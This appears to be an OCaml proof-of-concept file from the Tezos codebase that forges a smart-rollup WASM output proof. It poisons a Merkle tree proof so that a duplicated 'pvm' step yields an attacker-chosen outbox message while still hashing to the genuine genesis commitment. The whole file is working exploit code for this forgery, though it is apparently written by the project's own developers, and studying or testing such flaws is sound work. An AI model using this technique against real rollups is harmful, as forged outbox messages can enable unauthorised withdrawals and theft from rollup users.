(*****************************************************************************)
(*                                                                           *)
(* SPDX-License-Identifier: MIT                                              *)
(* SPDX-FileCopyrightText: 2026 Functori <contact@functori.com>              *)
(* SPDX-FileCopyrightText: 2026 Nomadic Labs <contact@nomadic-labs.com>      *)
(*                                                                           *)
(*****************************************************************************)

(* Produces a smart-rollup WASM output proof for an outbox message the kernel
   never emitted, by poisoning the Merkle tree proof.

   The WASM PVM keeps its outbox under the directory [value/pvm]. In a tree
   proof that directory is an inode; when its root holds few enough entries it
   hashes as a flat node, so the hash depends only on the step -> subtree map
   and ignores which bucket each step sits in. We exploit that: take an honest
   proof that reads [value/pvm], and swap the [value] inode for a two-bucket
   one that lists the step ["pvm"] twice --

     - one bucket holds a fake [pvm] subtree carrying the attacker's outbox
       message; a reader resolves ["pvm"] to the bucket selected by its hash
       and gets this one;
     - the other bucket blinds the honest [pvm] subtree by its hash; the flat
       node hash keeps the last binding, so the whole proof still hashes to the
       genuine genesis state.

   The result verifies against the rollup's genesis commitment yet yields a
   forged outbox message.

   The message is claimed at outbox level 2, index 0. *)

module Pvm =
  (val Tezos_smart_rollup_wasm_in_memory.wasm_pvm_machine
         ~config:Tezos_scoru_wasm.Wasm_pvm_config.empty)

module Context = Tezos_context_memory.Context_binary
module Proof = Context.Proof
open Lwt_syntax

(* Boot-sector install constants; they must match the on-chain rollup so the
   forged proof's start state is exactly the genesis commitment. *)
let ticks_per_snapshot = Z.of_int64 50_000_000_000_000L

let outbox_validity_period = 241_920l

let outbox_message_limit = Z.of_int 100

(* The outbox message is forged at this position. *)
let forged_level = 2l

let forged_index = 0

let non_negative n =
  Stdlib.Option.get (Tezos_base.Bounded.Non_negative_int32.of_value n)

let input ~level ~counter =
  Tezos_scoru_wasm.Wasm_pvm_state.
    {inbox_level = non_negative level; message_counter = Z.of_int counter}

let internal kind payload =
  Tezos_scoru_wasm.Pvm_input_kind.Internal_for_tests.to_binary_input
    (Internal kind)
    payload

(* Run the PVM until it asks for the next input. *)
let rec settle state =
  let* info = Pvm.get_info state in
  match info.input_request with
  | No_input_required ->
      let* state, _ =
        Pvm.compute_step_many
          ~wasm_entrypoint:Tezos_scoru_wasm.Constants.wasm_entrypoint
          ~max_steps:Int64.max_int
          state
      in
      settle state
  | _ -> return state

(* Boot the echo kernel with no inbox: this is the genesis commitment state. *)
let genesis_state kernel =
  let* state =
    Pvm.initial_state Tezos_scoru_wasm.Wasm_pvm_state.V7 (Pvm.empty_state ())
  in
  let* state =
    Pvm.install_boot_sector
      ~ticks_per_snapshot
      ~outbox_validity_period
      ~outbox_message_limit
      kernel
      state
  in
  settle state

(* Feed a whole inbox level carrying a single external [message]; the echo
   kernel copies it to its outbox. *)
let feed_level ~level message state =
  let info_per_level =
    Data_encoding.Binary.to_string_exn
      Data_encoding.(tup2 Time.Protocol.encoding Block_hash.encoding)
      (Time.Protocol.epoch, Block_hash.zero)
  in
  let step ~counter payload state =
    let* state = Pvm.set_input_step (input ~level ~counter) payload state in
    settle state
  in
  let* state = step ~counter:0 (internal Start_of_level None) state in
  let* state =
    step ~counter:1 (internal Info_per_level (Some info_per_level)) state
  in
  (* "\001" is the external-message tag. *)
  let* state = step ~counter:2 ("\001" ^ message) state in
  step ~counter:3 (internal End_of_level None) state

(* State in which the attacker's outbox message has been emitted at
   [forged_level]. *)
let state_with_outbox kernel message =
  let* state = genesis_state kernel in
  feed_level ~level:forged_level message state

let output_id =
  Tezos_scoru_wasm.Wasm_pvm_state.
    {
      outbox_level = non_negative forged_level;
      message_index = Z.of_int forged_index;
    }

let read_forged_output state =
  let* output = Pvm.get_output output_id state in
  return (state, output)

(* The subtree bound to [step] in a proof node. A proof node is a tree of
   inode constructors; we only need to follow it down to [step]. *)
let rec inode_lookup step : Proof.inode_tree -> Proof.tree option = function
  | Inode_values bindings -> Stdlib.List.assoc_opt step bindings
  | Inode_tree {proofs; _} ->
      Stdlib.List.find_map (fun (_, child) -> inode_lookup step child) proofs
  | Inode_extender {proof; _} -> inode_lookup step proof
  | Blinded_inode _ -> None

let lookup step : Proof.tree -> Proof.tree = function
  | Node bindings -> Stdlib.List.assoc step bindings
  | Inode {proofs; _} ->
      Stdlib.Option.get
        (Stdlib.List.find_map
           (fun (_, child) -> inode_lookup step child)
           proofs)
  | Extender {proof; _} -> Stdlib.Option.get (inode_lookup step proof)
  | _ -> invalid_arg "lookup"

(* Rebind [step] to [value] in a proof node, keeping its shape. *)
let rec inode_set step value : Proof.inode_tree -> Proof.inode_tree = function
  | Inode_values bindings ->
      Inode_values
        (List.map (fun (s, t) -> (s, if s = step then value else t)) bindings)
  | Inode_tree {length; proofs} ->
      Inode_tree
        {
          length;
          proofs = List.map (fun (i, t) -> (i, inode_set step value t)) proofs;
        }
  | Inode_extender e ->
      Inode_extender {e with proof = inode_set step value e.proof}
  | Blinded_inode _ as t -> t

let set step value : Proof.tree -> Proof.tree = function
  | Node bindings ->
      Node
        (List.map (fun (s, t) -> (s, if s = step then value else t)) bindings)
  | Inode {length; proofs} ->
      Inode
        {
          length;
          proofs = List.map (fun (i, t) -> (i, inode_set step value t)) proofs;
        }
  | Extender e -> Extender {e with proof = inode_set step value e.proof}
  | _ -> invalid_arg "set"

(* The WASM PVM proof is abstract but is concretely a binary-context tree
   proof; coerce so we can rewrite one of its nodes. *)
let as_tree_proof : Pvm.proof -> Proof.tree Proof.t = Obj.magic

let of_tree_proof : Proof.tree Proof.t -> Pvm.proof = Obj.magic

let forge ~kernel ~message =
  let* genesis = genesis_state kernel in
  let* poisoned = state_with_outbox kernel message in
  let context = Context.make_empty_context () in
  let proof_of state =
    Pvm.produce_proof context state read_forged_output
    |> Lwt.map (fun p -> as_tree_proof (fst (Stdlib.Option.get p)))
  in
  (* Honest proof of reading [value/pvm] on the genesis state, and a proof
        over the state that did emit the outbox, from which we lift the fake
        [pvm] subtree. *)
  let* honest = proof_of genesis in
  let* forged_source = proof_of poisoned in
  let fake_pvm = lookup "pvm" (lookup "value" forged_source.state) in
  let* honest_pvm =
    Context.Tree.find_tree (Obj.magic genesis) ["value"; "pvm"]
  in
  let honest_pvm_hash = Context.Tree.hash (Stdlib.Option.get honest_pvm) in
  (* The poisoned [value] inode: the step ["pvm"] appears in both buckets. *)
  let poisoned_value : Proof.tree =
    Inode
      {
        length = 2;
        proofs =
          [
            ( 1,
              Inode_tree
                {
                  length = 2;
                  proofs =
                    [
                      (0, Inode_values [("pvm", fake_pvm)]);
                      (1, Inode_values [("pvm", Blinded_node honest_pvm_hash)]);
                    ];
                } );
          ];
      }
  in
  let forged =
    of_tree_proof {honest with state = set "value" poisoned_value honest.state}
  in
  (* Output proof = tree proof followed by (outbox level, index, message). *)
  return
    (Data_encoding.Binary.to_string_exn Pvm.proof_encoding forged
    ^ Data_encoding.Binary.to_string_exn Data_encoding.int32 forged_level
    ^ Data_encoding.Binary.to_string_exn Data_encoding.n (Z.of_int forged_index)
    ^ message)
